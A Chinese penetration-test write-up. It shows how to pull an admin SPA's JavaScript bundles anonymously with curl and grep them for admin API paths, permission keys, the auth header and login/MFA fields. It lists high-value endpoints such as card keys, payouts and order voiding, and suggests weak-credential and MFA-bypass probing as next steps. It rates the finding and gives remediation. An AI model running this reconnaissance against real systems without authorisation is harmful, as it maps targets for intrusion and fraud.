# 运营后台 SPA 前端资源零鉴权：全量 chunk / 管理 API 路径 / RBAC 权限点 / 鉴权头契约

## 适用场景 / 原理

umi / webpack 构建的运营后台，主包与异步 chunk 以静态文件托管、未做访问控制。三类资产叠加后，后台暴露面可被完整测绘：

1. **壳页**（几百字节）直接引用主包 `umi.<hash>.js`；
2. **主包**（本例 1.25MB，未压缩）内含 `i.u=function(v){return ""+({...页面名...}+"."+{...hash...}[v]+".async.js")}` 形式的 chunk 映射表 → 枚举全部页面；
3. **preload_helper.<hash>.js**（本例 13.6KB）内联 webpack 分包清单 `f:[["xxx.async.js",id],...]` → 枚举全部 chunk 文件名并按名直接下载；
4. bundle 内的 axios 拦截器明文给出鉴权头名与 localStorage 键名，权限点常量给出后端 RBAC 的完整键空间。

价值：把「后台有哪些高危写操作、哪些接口能出卡/出凭证/改订单状态/改提现」从盲探变成一份带路径清单的地图，后续针对具体端点的鉴权漏配探测与弱凭据验证成本大幅下降。

## 前置条件

- 后台域名可达（常见 `admin.<主域>`），后端同源或独立在 `api.<主域>`。
- **零 Cookie / 零 Token / 零账号**。
- 桌面浏览器 UA；必须直连（`curl --noproxy '*'`，走 mitm 代理常被改写或返回假阴性）。
- 只读 GET，串行下载，间隔 ≥2s，不做并发压测。

## 复现步骤

### 步骤 0：取壳页与主包/预加载器文件名（每次现取，哈希随构建变化）

```bash
H=https://admin.<主域>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" "$H/" -o index.html -w '[%{http_code} %{size_download}B]\n'
grep -oE '<script src="[^"]+"' index.html
# 典型：<script src="/umi.4d94680c.js"></script>
#       <script src="/preload_helper.57d6d2da.js"></script>
```

### 步骤 1：主包匿名下载

```bash
curl -sS --noproxy '*' -A "$UA" "$H/umi.<hash>.js" -o umi.js -w '[%{http_code} %{size_download}B]\n'
# 本例：200 / 1,252,198B
```

判据是 **200 + application/javascript + 1MB 级体积**；若返回 HTML（几百 B），说明 URL 打错落到了 SPA history fallback。

### 步骤 2：拉 preload_helper，按分包清单下载全部 async chunk

```bash
curl -sS --noproxy '*' -A "$UA" "$H/preload_helper.<hash>.js" -o preload.js -w '[%{http_code} %{size_download}B]\n'
# 本例：200 / 13,631B，内联清单 142 条

grep -oE '"[A-Za-z0-9_~.-]+\.async\.js"' preload.js | tr -d '"' | sort -u > chunks.txt
mkdir -p chunks
while read -r f; do
  curl -sS --noproxy '*' -A "$UA" -o "chunks/$f" -w '%{http_code} %{size_download} %{url_effective}\n' "$H/$f"
  sleep 2
done < chunks.txt
# 本例：136/136 HTTP 200，合计 4.9MB；加上主包共 137 个 JS 全部匿名可取
```

chunk 名本身即业务信息（如 `p__Order__Reconcile.8099ed4a.async.js`、`p__Promoter__Commissions.f8d100a3.async.js`），下载前就能看出后台有哪些业务面。

### 步骤 3：从主包取鉴权实现（umijs module 内）

```bash
grep -oE '"(beaconai|admin)[^"]*"' umi.js | sort -u
grep -oE 'X-Admin-Token|localStorage\.getItem\([^)]*\)|baseURL:[^,}]*|timeout:[0-9]+' umi.js | sort -u
```

本例读到的实现（变量名随构建变，语义稳定）：

```js
var r="beaconai.admin.token", n="beaconai.admin.user", c="beaconai.admin.deviceToken:";
function o(){ return window.localStorage.getItem(r) || "" }
// axios request interceptors:
var je=(0,ye.LP)(), at=h()({}, _e.headers||{});
return je && (at["X-Admin-Token"]=je)
// baseURL:""（同源），timeout:15000
```

即：**鉴权头 = `X-Admin-Token`，值取 localStorage `beaconai.admin.token`**；`deviceToken` 前缀键 `beaconai.admin.deviceToken:` 说明存在按设备信任的 MFA 逻辑（前端契约，不代表服务端强校验，绕过需另测）。

### 步骤 4：提取管理 API 路径与权限点

```bash
# 管理面路径（正则按实际 bundle 形态微调；注意剥离尾部标点）
grep -rhoE '/api/[A-Za-z0-9_{}:$./-]+' umi.js chunks/*.js | sed 's/[.,;)]*$//' | sort -u > api_paths.txt
grep -c '^/api/admin/' api_paths.txt        # 本例 126

# 权限点常量（形如 order:cost_view，前端 Set(permissions).has(key) 判权）
grep -rhoE '"[a-z][a-z0-9_]+:[a-z][a-z0-9_]+"' umi.js chunks/*.js | sort -u
```

> 误报排除：前端 Vue/react-router 的 `/xxx/yyy` 是**页面路由**，不是后端 API。判据是字面量上下文——出现 `push(` / `path:` / route 配置即排除；后端路径以 `/api/` 前缀且与请求方法、`params/data` 同段出现。

### 步骤 5：登录契约与安全策略（可选，为弱凭据验证做输入）

```bash
# 从 chunk 映射表定位登录页 chunk
curl -sS --noproxy '*' -A "$UA" "$H/p__User__Login__index.<hash>.async.js" -o login.js
grep -oE '(username|password|totpCode|turnstileToken|deviceToken|trustDeviceDays):[^,}]+' login.js
# 本例：{username, password, totpCode, turnstileToken, deviceToken: $.Ju(username), trustDeviceDays: W ?? 0}

curl -sS --noproxy '*' -A "$UA" https://api.<主域>/api/admin/login-config
# 本例：200 {"success":true,"data":{"mfaReady":true,"mfaRequired":true,"ready":true,"required":true,"turnstileSiteKey":"0x..."}}
```

`deviceToken` / `trustDeviceDays` 由客户端自填 → 是「MFA 信任设备绕过」方向的验证输入；但仅凭前端契约不能主张绕过成立。

### 步骤 6：鉴权对照（定级必做，别把暴露面写成后台沦陷）

```bash
curl -sS --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code}\n' https://api.<主域>/api/admin/me
# 本例：401 {"code":"UNAUTHORIZED","message":"请先登录后台账号。"}
```

对照组成立 ⇒ 泄露的是接口清单/字段语义/权限模型，后端业务面仍有门，本条目定 info-leak（medium），不是越权或数据泄露。

## 判据（四条同时成立才命中）

1. `GET /` 返回 200 且体积只有数百字节，HTML 引用 `/umi.<hash>.js`；
2. 主包 200、`application/javascript`、1MB 级，且可 grep 出 chunk 映射表与 axios 拦截器；
3. `preload_helper.<hash>.js` 200，内联 `f:[["*.async.js",id],...]` 清单，逐条下载全部 200；
4. bundle 内可提取 ≥100 条 `/api/admin/*` 路径与 `xx:yy` 形态的权限点常量，且 `/api/admin/me` 仍 401。

**证伪条件**：任一 JS 需鉴权（401/403）才可下载，或 bundle 内不存在 `/api/admin/*` 路径与权限点常量 → 本结论不成立。

## 本例提取到的管理面速查（126 条中的关键集合，前缀 `/api/admin/`）

订单交付 / 作废（直接决定「有没有发货、能不能重发」）：

```
/orders
/orders/{id}
/orders/{id}/deliver
/orders/{id}/void
/orders/{id}/deliveries/manual
/orders/{id}/deliveries/manual-entry
/orders/{id}/deliveries/resend
/orders/{id}/delivery/fulfillment
/orders/{id}/delivery/prepaid
/orders/{id}/resend-mail
/orders/batch-void
```

兑换凭证 / 卡密 / 发卡（「拿兑换凭证」的直接入口）：

```
/fulfillment/card-keys
/fulfillment/batches
/fulfillment/manual-sales
/site-redemption/codes
/site-redemption/orders
/site-redemption/import
```

资金下发 / 提现 / 分佣（「资金下发链路」的直接入口）：

```
/payment-code-pool
/payment-settings
/crypto-payments/monitor
/crypto-payments/intents/
/crypto-payments/exceptions/
/payouts
/commissions
/commission-ledger
/delivery-commissions/settle
```

> 说明：`intents/`、`exceptions/` 在 bundle 内以相对片段出现，归并到 `/api/admin/crypto-payments/` 前缀；实际调用前用一条阴性对照路径校准前缀。

RBAC / 账号 / 安全审计（提权与留痕面）：

```
/rbac/accounts
/rbac/roles
/rbac/permissions
/login-locks
/login-locks/unlock
/security/ip-bans
/audit-logs
/operation-logs
/access-logs
/totp
/totp/enroll
/totp/confirm
/change-password
```

商品面：`/catalog/listings/{id}/...`

## 权限点速查（本例 60+ 中的高价值项）

```
order:cost_view          order:detail_cost_view    order:update
redeem:reveal            redeem:export             email_record:reveal
payout:manage            delivery:replace          fulfillment:operate
login_lock:manage        admin_user:manage         supplier:cost_view
```

用途：判断某个后台账号「能看到什么、能改什么」，以及某一管理端点漏配鉴权时的实际危害上限。

## 同 bundle 内的对外接口清单（区分管理面 / 用户面，避免打错面）

```
/api/content/site
/api/content/pay-qr
/api/products/listed
/api/orders
/api/orders/:orderNo
/api/redeem/submit
/api/redeem/verify
/api/invite-codes/verify
/api/order-security/config
```

管理面在 `admin.<主域>` 的 bundle 里，业务后端在 `api.<主域>`；**把 SPA 域当 API 域打会得到 SPA 404/HTML 假阴性**。

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 静态资源 401/403 | 该部署给静态面加了门，本条不成立 |
| 所有路径都 200 且返回同一 HTML | SPA history fallback；必须按真实文件后缀/哈希请求，不能把 HTML 当 JS |
| 主包名 404 | 哈希随构建变化，从 `GET /` 的 `<script src>` 现取，不要抄死值 |
| 拿不到 chunk 清单 | `preload_helper.<hash>.js` 名字也随构建变化；退化方案：从主包 `i.u=` 映射表还原 |
| bundle 单行压缩难读 | 用 `grep -oE` 直接取字面量，不要求格式化 |
| 提取到大量「前端路由」 | 见步骤 4 误报排除：`push(`/`path:` 上下文是页面路由 |
| 代理 502 / 响应被改写 / TLS 抖动 | 改 `curl --noproxy '*'` 直连；带桌面 UA |
| 只看到登录相关接口 | 没下载 async chunk；80% 业务路径在 chunk 里，主包只有框架与公共模块 |
| 下载中途 429/超时 | 串行 + `sleep 2`，分批重试，不做并发压测 |

## 影响边界

- **未认证可取得**：全量管理 API 路径、请求体字段语义、RBAC 权限点键空间、鉴权头名称、localStorage 会话键名、MFA/Turnstile 策略与 siteKey、完整页面/功能清单。
- **不包含**：任何业务数据、任何有效 token、任何账号口令；**不构成登录绕过，不要写成「后台已沦陷」**。
- 定级：单独 medium（信息面）。真正的危害取决于后续对具体端点的鉴权漏配探测与弱凭据验证结果。
- 处置建议：静态产物可保留，但应把 `/api/admin/*` 逐端点做鉴权矩阵复核，尤其上表中的 deliver / void / card-keys / payouts / rbac 写操作。